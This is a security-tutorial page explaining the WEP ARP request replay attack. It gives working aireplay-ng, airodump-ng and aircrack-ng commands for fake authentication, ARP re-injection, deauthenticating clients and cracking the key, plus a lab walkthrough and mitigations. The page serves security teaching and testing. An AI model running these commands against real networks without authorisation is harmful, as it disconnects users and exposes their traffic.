# ARP Request Replay Attack

Part of [Chop-Chop & Packet Replay Attacks](Readme.md). The ARP request replay attack is the classic, most reliable way to generate WEP initialization vectors quickly by capturing a single ARP request and re-injecting it thousands of times to force the AP to emit fresh IVs for aircrack-ng.

## Overview

Cracking a WEP key with aircrack-ng needs a large volume of IVs — roughly 20,000–50,000 for a 64-bit key and 100,000+ for 128-bit. On a quiet network those IVs would take hours to accumulate. The ARP replay attack (`aireplay-ng -3`) captures one legitimately encrypted ARP request and replays it in a tight loop. Each replay makes the AP broadcast a new ARP reply with a **new IV**, rapidly filling the capture. It is the default first choice for WEP and is almost always paired with fake authentication (`-1`).

- WEP only
- Turns a single ARP into a flood of unique IVs
- Requires an ARP present on the network (or one forged via Chop-Chop/fragmentation)
- Implemented as `aireplay-ng -3`

---

## Theory

ARP requests are an ideal replay candidate: they are small, broadcast, and predictable in length, and the AP will faithfully relay each one. WEP has **no replay protection** — the protocol does not track IVs or sequence numbers to reject duplicates. So the same encrypted ARP frame can be injected endlessly, and every time it traverses the AP the AP encrypts the resulting ARP reply with a **freshly chosen IV**. The attacker does not need to decrypt anything; they simply harvest the growing stream of IVs, which aircrack-ng's statistical attacks (PTW/FMS/KoreK) then exploit to recover the key.

> The attack does not read the ARP's contents. It only needs the AP to keep answering, and each answer donates one more IV.

---

## How It Works

1. Put the adapter in monitor mode and lock onto the target channel/BSSID.
2. Fake-authenticate with the AP so it accepts injected frames from your MAC.
3. Start `aireplay-ng -3`; it listens for an ARP request on the network.
4. Once an ARP is seen, it is re-injected as fast as the link allows.
5. The AP relays each replay, generating a new IV per cycle.
6. airodump-ng's `#Data` column climbs quickly; run aircrack-ng once enough IVs are collected.

If the network has no natural ARP traffic, generate one first: deauthenticate a client to trigger its ARP, or forge an ARP from a keystream recovered via [Chop-Chop](Chop-Chop-Attack.md) or [fragmentation](Fragmentation-Attack.md).

---

## Commands

Enable monitor mode and start capturing to disk:

```bash
airmon-ng start wlan0
airodump-ng --channel <CH> --bssid <BSSID> --write arpreplay wlan0mon
```

Fake-authenticate (associate) with the AP:

```bash
aireplay-ng -1 0 -a <BSSID> -h <YOUR_MAC> wlan0mon
```

Run the ARP request replay attack:

```bash
aireplay-ng -3 -b <BSSID> -h <YOUR_MAC> wlan0mon
```

| Flag | Meaning |
|---|---|
| `-3` | ARP request replay mode |
| `-b` | Target AP MAC (BSSID) |
| `-h` | Source MAC (must match the fake-auth MAC) |
| `-x <pps>` | Optional injection rate cap |
| `-r <file>` | Optional: replay a specific/forged packet from a file |

Crack once IVs are sufficient (can run concurrently — aircrack-ng re-reads the growing file):

```bash
aircrack-ng arpreplay-01.cap
```

Optionally force an ARP by deauthenticating a connected client:

```bash
aireplay-ng -0 5 -a <BSSID> -c <CLIENT_MAC> wlan0mon
```

---

## Example / Lab Walkthrough

Target `AP 50:D4:F7:47:82:46`, channel 1, attacker MAC `58:A0:23:DD:A3:10`.

```bash
airmon-ng start wlan0
airodump-ng --channel 1 --bssid 50:D4:F7:47:82:46 --write /tmp/arp wlan0mon
```

Second terminal:

```bash
aireplay-ng -1 0 -a 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 wlan0mon
aireplay-ng -3 -b 50:D4:F7:47:82:46 -h 58:A0:23:DD:A3:10 wlan0mon
```

Expected output once an ARP is captured:

```text
Saving ARP requests in replay_arp-0916-121530.cap
Read 128021 packets (got 41230 ARP requests and 40912 ACKs), sent 40000 packets...(500 pps)
```

Watch `#Data` in airodump-ng rise into the tens of thousands, then:

```bash
aircrack-ng /tmp/arp-01.cap
```

```text
KEY FOUND! [ 12:34:56:78:90 ]
Decrypted correctly: 100%
```

---

## Best Practices

- Always fake-authenticate first (`-1`); an unassociated source MAC gets its frames dropped.
- Keep the `-h` MAC identical between `-1` and `-3`.
- If no ARP appears, deauth a client (`-0`) to trigger one, or forge one from a recovered keystream.
- Run aircrack-ng in parallel against the live capture — it retries automatically as IVs grow.
- Prefer ARP replay as the default WEP IV generator; use fragmentation/Chop-Chop only to obtain a forged ARP when none exists.

---

## Security Considerations

- Proves WEP has **no replay protection** — a single frame can be weaponised indefinitely.
- The attack is high-volume and trivially flagged by a WIDS as anomalous injection.
- Authorised testing only.
- Mitigation: replace WEP with WPA2-AES (CCMP) or WPA3, which include replay counters and per-packet keys.

---

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `got 0 ARP requests` | No ARP traffic on network | Deauth a client, or forge an ARP |
| Frames sent but `#Data` static | Not associated | Re-run fake auth `-1` |
| `Denied (code 1)` on fake auth | MAC filtering / association reject | Try a different `-h`, check MAC allowlist |
| Very low pps | Weak signal / rate limiting | Improve position, add `-x` tuning |

---

## References

- Aircrack-ng ARP request replay: https://www.aircrack-ng.org/doku.php?id=arp-request_reinjection
- Aircrack-ng fake authentication: https://www.aircrack-ng.org/doku.php?id=fake_authentication
- aircrack-ng suite: https://www.aircrack-ng.org/

---

## Related
- [Chop-Chop & Packet Replay Attacks](Readme.md) — parent module
- [WEP-Cracking](../WEP-Cracking-Techniques/WEP-Cracking.md) — parent WEP attack workflow
- [Aireplay-ng](../WEP-Cracking-Techniques/Aireplay-ng.md) — provides the `-3` ARP replay and `-1` fake-auth modes
- [Aircrack-ng](../WEP-Cracking-Techniques/Aircrack-ng.md) — recovers the key from harvested IVs
- [Chop-Chop-Attack](Chop-Chop-Attack.md) — forges an ARP when none exists naturally
- [Fragmentation-Attack](Fragmentation-Attack.md) — alternative source of a forged ARP
- [Deauthentication-Attacks](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks.md) — triggers ARP traffic to replay
- [WiFi-Encryption-Protocols](../Wireless-Encryption-and-Authentication/WiFi-Encryption-Protocols.md) — WEP's missing replay protection
